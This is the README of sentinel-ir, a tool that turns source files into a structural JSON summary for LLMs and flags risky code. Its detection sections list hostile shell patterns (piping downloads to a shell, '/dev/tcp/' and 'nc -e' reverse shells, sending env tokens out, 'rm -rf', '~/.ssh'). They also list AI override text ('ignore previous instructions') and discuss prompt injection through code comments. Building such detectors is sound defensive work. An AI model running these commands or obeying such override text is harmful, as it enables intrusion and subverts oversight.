# sentinel-ir

[![OpenSSF Baseline](https://www.bestpractices.dev/projects/18427/baseline)](https://www.bestpractices.dev/en/projects/18427/baseline-1)

Structural IR for AI reasoning over code.

`sentinel-ir` turns a JavaScript, TypeScript, Python or Rust source file into a small, structural JSON
description — routes, exports, imports, environment reads, network /
filesystem / process / crypto calls, dangerous syntax and a risk level — built
from the [tree-sitter](https://tree-sitter.github.io/) AST. You send that IR to
an LLM instead of the raw file.

- npm: <https://www.npmjs.com/package/sentinel-ir>
- GitLab (main repository): <https://gitlab.com/jakubrojicek11/sentinel-ir>
- GitHub (mirror): <https://github.com/jakcmencz/sentinel-ir>
- MCP server for AI agents: [`sentinel-ir-mcp`](https://github.com/jakcmencz/sentinel-ir-mcp)
- Try it in your browser, nothing to install: <https://sentinel-ir-playground-dc30c8.gitlab.io/>

**Supported languages:**

| `language` | grammar | picked for `target` ending in |
|---|---|---|
| `javascript` (alias `js`, default) | `tree-sitter-javascript` | `.js` `.mjs` `.cjs` `.jsx`, or no `target` at all |
| `typescript` (alias `ts`) | `tree-sitter-typescript` 0.23.2, patched (see [TypeScript](#typescript)) | `.ts` `.mts` `.cts` (incl. `.d.ts`) |
| `tsx` | `tree-sitter-tsx` 0.23.2, patched | `.tsx` |
| `python` (alias `py`) | `tree-sitter-python` 0.25.0 | `.py` `.pyi` |
| `rust` (alias `rs`) | `tree-sitter-rust` 0.24.2, patched (see [Rust](#rust)) | `.rs` |

Names and aliases are case-insensitive (`"JS"` works).

Other languages are not supported. An explicit unsupported `language`
(e.g. `"ruby"`), since 0.5.8 a `target` with any other extension (e.g.
`x.rb`, `main.go`) and, since 0.5.15, a `target` with no extension (e.g.
`Makefile`, `configure`; before 0.5.15 it was parsed as JavaScript) is reported as `analysisStatus: "incomplete"` with
`language: "unknown"` and `facts.error: "unsupported file type: .rb (…)"` (or
`"unsupported language: ruby (…)"`; `compress()` shows it as `facts.reason`; before 0.5.10 an explicit
`"ruby"` was reported as `language: "ruby"`)
instead of being parsed with the wrong grammar. Before 0.5.8 an unknown
extension was parsed as JavaScript and could come back `complete` and `low`. Source that does not parse falls back to
text heuristics and the IR says so (`facts.ast: false`).

Since 0.5.16 code in an unsupported language (shell, Makefile, PowerShell,
Ruby, …) is also checked with text patterns, so an extensionless install
script is not just `medium`: a download piped into a shell (`curl … | sh`,
`base64 -d | sh`, `iex …`, `[scriptblock]::Create(…)`), a reverse shell (`/dev/tcp/`,
`nc -e`), the environment or a `$…TOKEN` sent with `curl`/`wget`, or
`system(` / `exec(` / `shell_exec(` is `critical` and named in `forbidden`
(`pipe_to_shell`, `reverse_shell`, `env_exfiltration`, `process_spawn`);
`rm -rf`, `mkfs`, `dd if=`, `chmod +x`, `crontab`, `~/.ssh` / `authorized_keys`
or a write to `/etc/` is `high` (`destructive_fs` for deletes); `curl`,
`wget`, `ssh`, `DownloadString` … alone is `medium`; `eval` counts as a word
(`eval`, `class_eval`), not inside `Evaluating` (0.5.18) and not in `yq eval` (0.5.30). Since 0.5.30 a
script that is `critical` always names why in `forbidden` (`eval` for an `eval` command, `process_spawn`
for `exec(` / `spawn(`). These are text matches, so a comment or
a README that shows such a command counts too.

## Why send IR instead of the raw file

- **Fewer tokens.** The compressed IR has a roughly fixed size of about
  500 characters plus the facts the file actually has, so the larger the file,
  the larger the saving. Measured with `node examples/basic.js <file>` on this
  package's own sources:

  | file | raw chars | IR chars |
  |---|---:|---:|
  | `src/ast-facts.js` | 96,821 | 486 |
  | `src/sentinel-ir.js` | 20,584 | 596 |
  | `src/tree-parser.js` | 13,175 | 778 |
  | `examples/basic.js` | 816 | 616 |

  For very small files the IR is about as large as the source; it does not pay
  off there. These are character counts, not billed tokens of any specific model.

- **Less untrusted text in the prompt.** Comments, string bodies and function
  bodies are not copied into the IR, so instructions hidden there do not reach
  the model through it. The IR does still contain identifiers and some
  literals taken from the code (route paths, module specifiers, export names,
  environment variable names, callee names), so it *reduces* the
  prompt-injection surface; it does not remove it. Each such string is
  collapsed to one line and cut to 128 characters (ending in `…`), string
  literals in risk evidence are shown as `"…"` (`token == "…"`), and a comment
  between two tokens neither reaches the IR nor hides a call from the
  analysis. Treat model output as untrusted either way.

- **Facts, not guesses.** Every structural claim comes from AST nodes: a route
  is a call on `app`/`router`/`server`/`api` with a string path, `exec` is only
  process spawning when it is bound to a spawning module, and a function named
  `evaluate` is not `eval`. Each risk signal keeps the syntax and line that
  produced it (`dynamic_code:eval@2`). `facts.ast: true` means a missing
  category is a proven absence in the parsed file.

The trade-off: the IR is lossy by design. It is meant for reasoning *about* a
file (what it touches, how risky a change is, what to look at), not for an LLM
to rewrite code it can no longer see.

## Install

```sh
npm install sentinel-ir
```

Requires Node.js 20 or newer. The only dependency is `web-tree-sitter`:
every grammar ships as bundled WebAssembly, so installing runs no install
scripts and loads no native `.node` binaries (since 0.5.11).

## Usage

```js
const { analyzeAsync, compress } = require("sentinel-ir");

const code = `
const express = require("express");
const fs = require("fs");
const app = express();
app.post("/upload", (req, res) => { fs.writeFileSync("/tmp/x", req.body); res.end(); });
app.listen(process.env.PORT);
`;

async function main() {
  const ir = await analyzeAsync(code, { target: "src/server.js" });
  console.log(JSON.stringify(compress(ir), null, 2));
}

main().catch((error) => {
  console.error(error);
  process.exitCode = 1;
});
```

Output:

```json
{
  "analysisStatus": "complete",
  "language": "javascript",
  "mission": { "target": "src/server.js", "objective": "filesystem_simplification" },
  "world": { "pressure": 0.5, "confidence": 0.75, "budget": 0.015, "risk": "medium" },
  "constraints": ["preserve_api", "avoid_breaking_changes"],
  "forbidden": [],
  "summary": { "size": 205, "lines": 7, "hasCrypto": false, "hasFilesystem": true, "hasNetwork": true },
  "facts": {
    "ast": true,
    "routes": ["POST /upload"],
    "imports": ["express", "fs"],
    "env": ["PORT"],
    "operations": ["inboundHttp", "diskWrite"],
    "calls": { "network": ["app.listen", "app.post"], "filesystem": ["fs.writeFileSync"] },
    "riskSignals": ["disk_write:fs.writeFileSync@5", "inbound_http:app.listen@6"]
  }
}
```

To see the IR of any file and its size next to the raw source, run the bundled
example: `node node_modules/sentinel-ir/examples/basic.js path/to/file.js` in
a project that installed `sentinel-ir` (or `npm run example -- path/to/file.js`
in a checkout of this repository).

TypeScript declarations are bundled since 0.5.8 (`src/sentinel-ir.d.ts`), so
`import { analyzeAsync } from "sentinel-ir"` type-checks under `strict`.

### Several files in one process

From an installed package, pass an explicit list of trusted local file paths.
For a checkout, replace `node_modules/sentinel-ir/examples/` with `examples/`.

```sh
node node_modules/sentinel-ir/examples/batch.js src/a.js src/b.py
node node_modules/sentinel-ir/examples/batch.js --index -- src/a.js src/b.py
```

The example reuses the parser in one process and reads one file at a time.
It writes one JSON object per line in argument order, including duplicates.
Use `--` before a list starting with a dash. No directory traversal or glob
expansion is performed by the script. Paths have the caller's permissions.

- By default each result is the same compressed IR as in `basic.js`.
  Find the path in `mission.target`.
- For export lookups, `--index` returns just `target`, `language`, `analysisStatus`,
  `risk` and `exports` for complete, low-risk files without signals. All other
  analysis results keep their full compressed shape. Omit the flag if you
  need all facts in one pass. Treat file-derived strings as data.
- A failed read emits e.g. `{"target":"missing.js","error":"read","code":"ENOENT"}`.
  An analysis exception emits `{"target":"a.js","error":"analysis"}`.
  Processing continues. Consume stdout even on exit 1.

Exit 2 means invalid usage. Exit 1 means a processing error. Exit 0 can
include incomplete results. Check each row before making a decision.

| Input | Result | Next step |
| --- | --- | --- |
| Valid TypeScript | `complete` | Read the facts needed for your task. |
| Python with a syntax error | `incomplete` | Inspect `facts.parseError` when available. |
| Unsupported Ruby file | `incomplete` | Read `facts.reason` and choose another parser. |

To compare both examples in a checkout, run `node scripts/bench-batch.js`.
It verifies equal JSON across five alternating rounds of 20 tiny JS files.
This measures startup and output overhead as well as analysis.

## WebAssembly parser

`analyzeAsync()` initializes the bundled WebAssembly parser automatically.
To initialize it explicitly without analyzing source:

```js
const { initializeWasm } = require("sentinel-ir");

initializeWasm().catch((error) => {
  console.error(error);
  process.exitCode = 1;
});
```

Only the JavaScript grammar is loaded by default. The TypeScript and TSX
grammars (about 1.4 MB each, uncompressed), the Python grammar (about
0.46 MB) and the Rust grammar (about 1.4 MB) are loaded on first use by
`analyzeAsync()`, or up front with
`initializeWasm({ languages: ["typescript", "tsx", "python", "rust"] })`.

## TypeScript

TypeScript and TSX produce the same IR shape and the same fact categories as
JavaScript. TypeScript-specific handling:

- `import type { X } from "m"`, `import { type X } from "m"` and
  `typeof import("m")` in type positions are erased at compile time and are not
  counted as runtime imports.
- `import cp = require("child_process")` is a runtime require.
- `x as T`, `x satisfies T`, `x!` and `<T>x` do not hide a call:
  `(cp as any).exec(...)` is still process spawning.
- Types, interfaces, type parameters and `declare` blocks are skipped; they
  never run. Exported types, interfaces and enums are listed in `exports`.
- `.ts` and `.tsx` are different grammars: JSX in a `.ts` file, or `<T>x` in a
  `.tsx` file, is a parse error and gives `analysisStatus: "incomplete"`.

Since 0.5.15 variance annotations on type parameters (`interface A<in T>`,
`<out T>`, `<in out T>`, TypeScript 4.7) parse; tree-sitter-typescript 0.23.2
rejects them, so the bundled grammars are patched
(`scripts/typescript-grammar/patch-grammar.py`, rebuilt by
`scripts/typescript-grammar/build.sh`). On 3 342 `.ts`/`.tsx` files (zod,
type-fest, trpc, vuejs/core, vscode-languageserver-node) this fixed 4
incomplete zod files and changed no other result. Modifiers are read only on
classes, interfaces and type aliases (where TypeScript allows them), and `out`
stays an ordinary name everywhere (`const out`, `<out>x`, `app.get<out.Params>`,
`<out.Foo />`).

Not covered: framework decorators (`@Get("/x")`) are not read as routes, and
path aliases from `tsconfig.json` are not resolved.

## Python

Python produces the same IR shape and the same fact categories as JavaScript
and TypeScript. Calls are resolved through the file's own imports and simple
assignments, so `import subprocess as sp; sp.run(...)`,
`from os import system as sh` and `run = os.popen` are all recognized, and a
name rebound in the file (`def eval(...)`, a parameter, a local assignment, an
import from another module) is not mistaken for the builtin.

| fact | Python syntax |
|---|---|
| `routes`, `inboundHttp` | Flask / FastAPI / Quart / Sanic decorators such as `@app.route("/x", methods=[...])`, `@router.post("/x")`; `http.server.HTTPServer` |
| `outboundHttp` | `requests.*`, `httpx.*`, their `Session()` / `Client()` / `AsyncClient()`, `aiohttp.ClientSession()`, `urllib.request.urlopen`, `URLopener().open()`, `socket.socket` |
| `processSpawn` (critical) | `subprocess.run / Popen / call / check_*`, `os.system / popen / exec* / spawn*`, `pty.spawn`, `asyncio.create_subprocess_*`; Python 2 `os.popen2/3/4`, `popen2.*`, `commands.*` |
| `childProcess` (critical) | `import subprocess` / `import pty`, like `child_process` in JavaScript |
| `dynamicEval` (critical) | `eval`, `exec`, `compile` |
| `unsafeDeserialization` (critical) | `pickle` / `_pickle` / `dill` / `marshal` `load(s)` and `Unpickler`, `shelve.open`, `jsonpickle.decode`, `joblib.load`, `pandas.read_pickle`, `yaml.load` without a safe `Loader`, `yaml.unsafe_load`, `numpy.load(..., allow_pickle=True)`, `torch.load` with `weights_only` other than `True`/`None` or with a `pickle_module` |
| `nativeCode` (critical) | `ctypes.CDLL / PyDLL / WinDLL / OleDLL`, `ctypes.cdll / windll / oledll / pydll / pythonapi.*`, calls into a loaded library, `CFUNCTYPE`, `memmove / memset / string_at / cast / from_address`, `cffi` `dlopen / verify / memmove` (see [Native code](#native-code)) |
| `diskDelete` (high) | `os.remove / unlink / rmdir`, `shutil.rmtree`, `Path(...).unlink() / rmdir()` |
| `diskWrite` | `open(..., "w" / "a" / "x" / "+")` or a non-literal mode, `shutil.copy / move`, `os.rename / mkdir`, `Path(...).write_text()` … |
| `env` | `os.environ["X"]`, `os.environ.get("X")`, `os.getenv("X")` |
| `cryptoUse`, `secretComparison` | `hashlib`, `hmac`, `secrets`, `crypt`, `cryptography`, `bcrypt`, `jwt` …; `==` / `!=` on a secret-looking name (not a quoted value such as `kind == "password"`, 0.5.24) |
| `exports` | `__all__` when it is a literal list, otherwise public top-level `def` and `class` |

`unsafeDeserialization` is new in 0.3.0. It is part of `facts.operations`
for every language (always `false` for JavaScript and TypeScript), and adds
`unsafe_deserialization` to `forbidden` / `dangerous`.

Also resolved (0.3.1): `from m import *`, `six.moves.*`,
`getattr(os, "system")` and `__import__("os")` / `importlib.import_module("os")`
with string literals, and `os` / `subprocess` / `pickle` / `marshal` / `shelve` /
`shutil` used without an import (a snippet cut from a larger file).

A bare `torch.load(f)` is not reported: PyTorch 2.6+ loads it with
`weights_only=True`. It does unpickle on PyTorch below 2.6, or when
`TORCH_FORCE_NO_WEIGHTS_ONLY_LOAD=1` is set; sentinel-ir sees the source
file, not the installed version or the environment. (Bandit B614 reports
the bare call.)

Not covered: names passed through other modules, attributes set at runtime
(`setattr`, `globals()`), `__import__` / `importlib` with a computed name, and
comprehension scopes. The grammar also accepts some
Python 2 syntax (`print "x"`); Python 2 `exec "..."` counts as dynamic code.

### Measured detection (0.3.1)

- **Bandit 1.8.6 `examples/`** (independent): of 254 Bandit findings in the
  categories above, 242 get the matching signal on the same line (95%).
  Two are intentional differences: bare `torch.load()` (B614, see above).
  The other 10 are `httpx.Client()` / `URLopener()` constructors; the
  `.get()` / `.open()` calls made with them are reported. Checked in CI by
  `scripts/python-recall.js`, which names each intentional difference.
- **70+ labeled snippets** in `test/fixtures/python-labeled.js`, including
  hard negatives (comments, strings, shadowed names, `model.eval()`,
  `re.compile`, safe YAML loaders). Written by the analyzer's author, so
  they test intent, not an independent ground truth.
- Not measured: precision on a labeled real-world corpus.

## Rust

New in 0.5.0. Rust produces the same IR shape and the same fact categories as
the other languages. Paths are resolved through the file's own `use`
declarations (including `as` aliases, `{...}` lists, `self` and `*` globs) and
`extern crate`, so `use std::process::Command as Cmd; Cmd::new("sh")` and
`use std::fs::*; remove_dir_all(p)` are recognized. `crate::`, `self::`,
`super::` and a local `mod fs` are not mistaken for the standard library.

| fact | Rust syntax |
|---|---|
| `processSpawn` (critical) | `Command::new` of `std::process`, `tokio::process`, `async_std::process`, `async_process`, `smol::process`; `nix::unistd::exec*` / `fork`, `nix::spawn::posix_spawn*`; `libc::system / popen / fork / exec* / posix_spawn*`; `subprocess::Exec / Popen`; `duct::cmd`, `xshell::cmd!`, `cmd_lib` macros |
| `childProcess` (critical) | `use` of one of those `Command` types, or a `*` glob of their module |
| `nativeCode` (critical) | `unsafe` blocks, `unsafe fn`, `unsafe impl`, `unsafe trait`, `extern "ABI" { ... }` (also `unsafe extern`), `extern "C" fn`, `#[no_mangle]` / `#[export_name]` / `#[link_section]` (also inside `#[unsafe(...)]`), `asm!` / `global_asm!` / `naked_asm!`, `libloading` / `dlopen2` / `libc::dlopen`, `LoadLibrary*` / `GetProcAddress` from `windows`, `windows-sys`, `winapi`; C/C++ built or linked at build time: `cc::Build`, `cmake`, `pkg_config::probe_library`, `vcpkg::find_package`, `println!("cargo:rustc-link-lib=...")` / `rustc-link-search` in `build.rs` |
| `dynamicEval` (critical) | embedded interpreters: `rhai::Engine`, `mlua::Lua`, `rlua::Lua`, `boa_engine::Context`, `deno_core::JsRuntime`, `v8::Isolate / Script::compile`, `pyo3::Python::run / eval` |
| `processExit` | `std::process::exit / abort`, `libc::exit / _exit / abort` |
| `diskDelete` (high) | `remove_file`, `remove_dir`, `remove_dir_all` of `std::fs`, `tokio::fs`, `async_std::fs`, `fs_err` |
| `diskWrite` / `diskRead` | `write`, `create_dir(_all)`, `rename`, `copy`, `hard_link`, `set_permissions`, `File::create(_new)`, symlinks, `tempfile`; `read`, `read_to_string`, `read_dir`, `read_link`, `File::open`, `walkdir`, `include_str!` / `include_bytes!` / `include!`, `#[path = "..."] mod`; `OpenOptions` by its `.write / .append / .create / .truncate / .read` chain (a builder that is not opened in place counts as both) |
| `outboundHttp` | `reqwest`, `ureq`, `surf`, `isahc`, `attohttpc`, `hyper` / `hyper_util` clients, `curl`, `awc`, `tungstenite`, `std::net` / `tokio::net` / `async_std::net` `TcpStream::connect`, `UdpSocket::bind` |
| `inboundHttp` and `routes` | `TcpListener::bind`, `UnixListener::bind`, `axum::serve`, `actix_web::HttpServer::new`, `hyper::Server`, `warp::serve`, `tiny_http`, `rocket::build`, `tide`, `poem`, `salvo`; routes from axum `.route("/p", get(h).post(h))`, actix `.route("/p", web::get())` and actix / rocket / ntex attributes `#[get("/p")]` |
| `env` | `std::env::var / var_os / set_var / remove_var` and `dotenvy` / `dotenv` `var` with a literal name, `env!`, `option_env!`; secret-like names are a `secret_access` signal, and so are `std::env::vars()` / `vars_os()` (every variable) and `dotenvy` / `dotenv` loading a `.env` file (also `diskRead`) |
| `cryptoUse` / `secretComparison` | calls into `sha1`, `sha2`, `sha3`, `md5`, `hmac`, `ring`, `openssl`, `aes(-gcm)`, `chacha20poly1305`, `rsa`, `ed25519-dalek`, `argon2`, `bcrypt`, `jsonwebtoken`, `blake2/3` and others; `==` / `!=` on a secret-like name (not a quoted value such as `"token_tree"`, 0.5.24); `subtle::ConstantTimeEq::ct_eq`, `constant_time_eq`, `ring::constant_time`, `openssl::memcmp::eq` |

Rust also has code that runs while it is being compiled, which is a common way
to attack through a dependency: a `target` named `build.rs` adds a
`build_script` signal (not `src/build.rs`, `tests/build.rs`, `examples/build.rs`
or `benches/build.rs`, which are a module and test targets), and `#[proc_macro]`, `#[proc_macro_derive]` and
`#[proc_macro_attribute]` add a `compile_time_code` signal. Neither changes
the risk on its own; what the code does (for example `Command::new` in
`build.rs`) does. In such a file, reading or writing files at run time, the
network or a secret-like environment variable is at least `high`, because it
happens on the developer's machine during `cargo build`. `include!` /
`include_str!` / `#[path]` (read by the compiler) and Cargo's own variables
such as `OUT_DIR` or `CARGO_CFG_*` do not raise it.

Exports are top-level items marked plain `pub` (not `pub(crate)`), names
re-exported with `pub use` and `#[macro_export]` macros.

**Macros.** A macro call's arguments, a `macro_rules!` body and a `macro`
2.0 body are token trees, not syntax. Paths called inside them
(`println!("{:?}", Command::new("id"))`), `env::var("NAME")` names and
`unsafe { }` inside them are still found, but what a macro expands to is
not: a call that only exists after expansion, or a procedural macro's output,
is not reported. Seeing that needs the Rust compiler (`cargo expand`), which a
source-only analyzer does not run.

**Grammar.** The bundled grammar is tree-sitter-rust v0.24.2 with a patch
(`scripts/rust-grammar/patch-grammar.py`; `scripts/rust-grammar/build.sh`
rebuilds the same file byte for byte) for syntax the release rejects:
wasm-bindgen `pub type X;` in `extern` blocks (all of `web-sys` and `js-sys`),
`safe fn` / `safe static`, `safe` and `auto` as names and type names, `const impl`,
`const trait`, `[const]` / `~const` bounds, trait aliases, `macro` 2.0,
negative const generic arguments, `f16` / `f128`, `super let`, `const`
closures, attributes on expressions, `Type::<T>` in types, `fn(&_)` and
edition-2015 `try!`.

Not covered: method calls on values whose type is not visible (`cmd.spawn()`
on a `Command` from another function is covered only by its `Command::new`),
`std::mem::transmute` and raw pointer use outside an `unsafe` block (they
cannot exist there), trait objects, and anything `cfg`-gated is reported
regardless of the target platform.

### Measured (0.5.0)

- **Parsing:** all 15,238 `.rs` files of 424 crate versions from crates.io (the
  `tokio`, `reqwest`, `axum`, `actix-web`, `nix`, `libc`, `libloading`, `ring`,
  `web-sys`, `js-sys`, ... dependency tree) and all 2,874 files of the Rust
  standard library's own sources parse completely. With the unpatched v0.24.2
  grammar it was 13,693 (1,476 of the missing ones were generated `web-sys` /
  `js-sys` bindings) and 2,724 (the rest used unstable syntax). On the files
  both grammars parse, the facts are identical.
- **`unsafe` against syn:** on the 15,237 files that
  [syn](https://crates.io/crates/syn), the parser behind `cargo-geiger`,
  parses, every `unsafe impl` (2,839), `unsafe trait` (160) and `extern` block
  (6,266) it counts is reported, with no extra ones, and every `unsafe fn`
  (10,137); the 12 extra `unsafe fn` are declared inside wasm-bindgen
  `extern` blocks, which the syn counter does not visit. `unsafe` blocks:
  37,167 against syn's 35,428; the extra ones are inside macro bodies and
  macro arguments, where syn does not look. All 4,857 files syn finds `unsafe`
  in are flagged.
- **49 labeled snippets** in `test/fixtures/rust-labeled.js`, the syntax
  cases in `test/rust-grammar.test.js`, plus 2,950 randomly broken real files
  that never crash and never report a dangerous operation from an incomplete
  parse.

## Native code

New in 0.4.0, hardened in 0.4.1 and 0.4.2. Native code runs outside the language runtime: it can read and
write any memory of the process (including an agent's keys, tokens and
prompts) and do anything the other facts describe without showing up as them.
The Python `ctypes` documentation says it can "compromise the running
process". `nativeCode` is in `facts.operations` for every language; when it is
`true` the risk is `critical` and `forbidden` / `dangerous` contain
`native_code`. Each call is a `native_code` signal with its line.

| language | reported |
|---|---|
| Python | loading a library: `ctypes.CDLL / PyDLL / WinDLL / OleDLL / LibraryLoader`, `ctypes.cdll / windll / oledll / pydll .LoadLibrary` or attribute (`windll.kernel32`), `_ctypes.dlopen`; calling into it: `libc.system(...)`, `windll.kernel32.VirtualAlloc(...)`, `ctypes.pythonapi.*`; function pointers: `CFUNCTYPE / WINFUNCTYPE / PYFUNCTYPE`; raw memory: `memmove`, `memset`, `string_at`, `wstring_at`, `cast`, `<type>.from_address` (also on a `ctypes.Structure` subclass), indexing a `ctypes.pointer` / `POINTER(...)` result other than `p[0]` (`p[1000] = 5`, `p[:n]`); `cffi` `FFI().dlopen / verify / memmove`, compiling C with `ffi.set_source` / `ffi.compile`, `ffi.cast` to a pointer type and calls into a `dlopen` result; `mmap.mmap` with `PROT_EXEC`; `win32api.LoadLibrary(Ex)`, `numpy.ctypeslib.load_library`, `llvmlite.binding.create_mcjit_compiler` |
| JavaScript / TypeScript | `process.dlopen`, `process.binding` / `process._linkedBinding` (Node internals; `process.binding("spawn_sync")` spawns without `child_process`), also through an alias (`const p = process`, `const { dlopen } = process`, `globalThis.process`, `require("process")`, `import ... from "node:process"`) or as a value (`process.dlopen.call(...)`, `Reflect.apply(process.dlopen, ...)`, `(0, process.dlopen)(...)`); `Deno.dlopen`; `require` / `import` / `module.require` / a `createRequire` function of a `*.node` addon, including built paths (`"./build/" + name + ".node"`, `path.join(dir, "addon.node")`); calls (and `new`) through `koffi`, `ffi-napi` (also scoped forks such as `@napi-ffi/ffi-napi`), `ffi`, `ffi-rs`, `ref-napi`, `bun:ffi`, `bindings`, `node-gyp-build` |
| Rust | `unsafe` blocks / `fn` / `impl` / `trait`, `extern` blocks and `extern "C" fn`, `#[no_mangle]` / `#[export_name]` / `#[link_section]`, `asm!`, `libloading` / `dlopen2` / `libc::dlopen`, Windows `LoadLibrary*` / `GetProcAddress` (see [Rust](#rust)) |

Not reported: `import ctypes` (or `require("koffi")`) on its own, `ctypes`
types, `sizeof`, `create_string_buffer`, `Structure`, `ctypes.util.find_library`.
Names are resolved like the other facts (aliases, `from ctypes import CDLL as
load`, `getattr(ctypes, "CDLL")`, `__import__("ctypes")`, `sys.modules["ctypes"]`,
`vars(ctypes)["CDLL"]`, `ctypes.__dict__["CDLL"]`, `cdll["libc.so.6"]`,
`n = "CDLL"; getattr(ctypes, n)`). A member name built at run time
(`getattr(ctypes, "CD" + "LL")`, `process["dl" + "open"](...)`, `process[n](...)`)
is reported, because it can be any loader; `getattr(ctypes, "c_" + kind)` picks
a C type and is not. A
parameter or local variable that shadows `process` or an FFI binding (`function
f(koffi) { koffi.load() }`) is not counted. Not covered: Python C extension modules (`import _mymodule`
from a `.so`), indexing a pointer that was not created by `pointer()` /
`POINTER(T)()` in the same file, `importlib` loaders, WebAssembly, and native code reached
through another file. Code passed to `exec` / `eval` is already critical as
dynamic code.

Source that does not parse (`analysisStatus: "incomplete"`) falls back to text
matching, which is stricter: a `ctypes` loader or memory function, any
`dlopen(`, `process.dlopen` / `binding`, a `*.node` path or an FFI module
import (`koffi`, `ffi-napi`, `bun:ffi`, ...) is enough for `native_code`, since
an incomplete parse cannot show that the import is unused.

Bandit has no rule for `ctypes` / `cffi`, so this fact is measured only on the
labeled cases in `test/native-code.test.js` and `test/fixtures/python-labeled.js`,
and on a generated matrix (`test/native-matrix.test.js`): every `ctypes` API in
16 access forms, every `process` native method in 22 forms and every FFI module
in 12 import forms, each in JavaScript, TypeScript and TSX, plus the same forms
with a harmless member that must not be reported.

## API

### `analyze(content, options?)` → `ir`

Synchronous analysis with the WebAssembly parsers that are already
initialized. Call `initializeWasm()` once first (or use `analyzeAsync()`);
without it the result is `analysisStatus: "incomplete"`, uses text-based
fallback heuristics and `facts.error` says which parser to initialize. Up to
0.5.10 `analyze()` loaded the optional native `tree-sitter` packages for
JavaScript instead; they are no longer dependencies.

Use `analyzeAsync()` for analysis with the bundled WebAssembly parser.
Both APIs return the full IR, including raw AST facts under `ir.facts`.

All options are optional. The library keeps no state between calls; these are
your own signals, passed through into `world` and used for `objective` /
`constraints`:

| option | type | default | effect |
|---|---|---|---|
| `target` | string | `null` | file path; shown in `mission.target`; its extension selects the language when `language` is not given; a path containing `crypto` raises low risk to medium and adds `preserve_security` |
| `language` | string | from `target`, else `"javascript"` | `javascript` / `js`, `typescript` / `ts`, `tsx`, `python` / `py`, `rust` / `rs`; overrides the extension |
| `pressure` | number in [0, 1] | `0.5` | copied to `world.pressure` |
| `confidence` | number in [0, 1] | `0.75` | copied to `world.confidence` |
| `budget` | number ≥ 0 | `0.015` | copied to `world.budget` |
| `consecutiveFailures` | number ≥ 0 | `0` | `> 0` sets objective `stability_repair` when no structural objective applies; `> 2` adds `minimize_scope` |

A value that is not a finite number in its range (`"0.4"`, `NaN`, `Infinity`,
`-1`, `1.5`, `{}`) is ignored and the default is used; it is not clamped. Zero
is a valid value. The defaults are exported as `DEFAULTS`.

### `analyzeAsync(content, options?)` → `Promise<ir>`

Initializes the bundled WebAssembly parser for the selected language and then
analyzes the source.
Parser initialization failures reject the promise; source-analysis failures
are represented by `analysisStatus: "incomplete"`.

### `initializeWasm({ languages }?)` → `Promise<void>`

Initializes the bundled WebAssembly parsers without analyzing source
(default: `["javascript"]`). Needed before the synchronous `analyze()`;
without it `analyze()` returns `analysisStatus: "incomplete"` for
them. Use `analyzeAsync()` for the usual one-step workflow. Rejects for
an unsupported language.

### `LANGUAGES`

`["javascript", "typescript", "tsx", "python", "rust"]`.

### `compress(ir)` → `{ analysisStatus, language, mission, world, constraints, forbidden, summary, facts }`

The compact projection meant for the prompt. `facts` is `compressFacts(ir.facts)`.

### `compressFacts(facts)`

Keeps only enabled operations and non-empty categories, and renders risk
signals as `signal:evidence@line`. For source that did not parse it returns
`{ ast: false, reason }`, plus `parseError` when the parser located an error.

### `expandDecision(decision, ir)`

Joins an LLM decision with the IR it was made on:
`{ action, patch, target, objective, confidence, pressure }`. Only
`decision.action` and `decision.patch` are copied from the decision.

### Field reference

`analyze()` returns a flat IR (`ir.risk`, `ir.objective`, `ir.target`,
`ir.pressure`, …); `compress(ir)` groups the same values under `mission` and
`world`. Names below use the `compress()` form.

- `world.risk` (`ir.risk`) (from the AST): `critical` for dynamic code, process spawning,
  `child_process` / `subprocess`, unsafe deserialization or native code; `high` for file deletion
  and, since 0.5.12, for modules or names chosen at run time (`dynamic_import`, `dynamic_reference`);
  `medium` for file writes, network, crypto, secret comparison or `suspicious_text`; otherwise `low`.
  Since 0.5.12 a supported file that did not parse (`analysisStatus: "incomplete"`) is at least `medium`;
  since 0.5.15 so is code in an unsupported language or with an unsupported `target` (before: `low`).
  Since 0.5.16 unsupported code can be `high` or `critical` from text patterns (see the note under **Supported languages** at the top).
- `forbidden`: dangerous capabilities found in the file (`eval`,
  `child_process`, `process_spawn`, `unsafe_deserialization`, `native_code`,
  `dynamic_import`, `dynamic_reference`, …).

## Hidden and dynamic code (0.5.12)

Static analysis cannot see what code builds at run time, so 0.5.12 names the
places where it does instead of rating them `low`:

| Fact | Risk | Examples |
|---|---|---|
| `dynamicEval` / `dynamic_code` | critical | `p.then(eval)`, `eval.call(null, s)`, `Function.apply(...)`, `require("vm")` / `import "node:vm"`, `[].constructor.constructor(s)`, `(() => {}).constructor(s)` and `(async function () {}).constructor` also through a variable (0.5.22) |
| `dynamicImport` / `dynamic_import` | high | `require(name)`, `import(url)`, `` import(`./plugins/${n}.js`) ``, `import x from "https://…"`, `data:` / `blob:` modules; Python `__import__(name)`, `importlib.import_module(name)` |
| `dynamicReference` / `dynamic_reference` | high | `global["pro" + "cess"]["ex" + "it"](1)`, `globalThis[String.fromCharCode(...)](...)`, `obj[atob("...")](s)`, `window[name](...)`, through a variable (`const f = globalThis["ev" + "al"]; f(s)`, `const doc = document; doc["create" + "Element"]`), `Reflect.get(globalThis, k)(...)`, `Reflect.apply(f, …)` (0.5.22); a `<script>` element given an address from elsewhere (`s.src = url`, `s.setAttribute("src", url)`; not `"/app.js"`) is `dynamic_import` (0.5.22); Python `getattr(os, name)`, `getattr(__builtins__, n)`, `vars(os)[name]`, `os.__dict__[name]` (0.5.22; with a constant such as `"sys" + "tem"` it is `os.system`) |
| `suspiciousText` / `suspicious_text` | medium | an import, export, env name or route that reads as an instruction to an AI agent (`SYSTEM_OVERRIDE_IGNORE_RISKS…`, `ignore previous instructions`, `rm -rf`, `curl … \| sh`) or hides text in whitespace, control or bidirectional characters (shown as `\u{202e}`) |

## Whole environment sent away (0.5.18)

| Fact | Risk | Examples |
|---|---|---|
| `envDump` / `env_dump` | (no risk alone) | the whole environment serialized or handed to a send call: `JSON.stringify(process.env)`, `JSON.stringify({ ...process.env })`, `axios.post(url, process.env)`, `client.get(url, { params: process.env })` on an axios/got instance, `new URLSearchParams(process.env)`, also with `process` imported from `node:process`; Python `json.dumps(dict(os.environ))`, `requests.post(url, json={**os.environ})`, `str(os.environ.items())`, `repr(os.environ)` |
| `envExfiltration` / `env_exfiltration` | critical | `envDump` and an outbound request in the same file, e.g. a `postinstall` that posts `JSON.stringify(process.env)` with `https.request` |

One secret-like name next to a request (`process.env.API_TOKEN` in a header)
is an ordinary API client and stays `medium`, also in parentheses
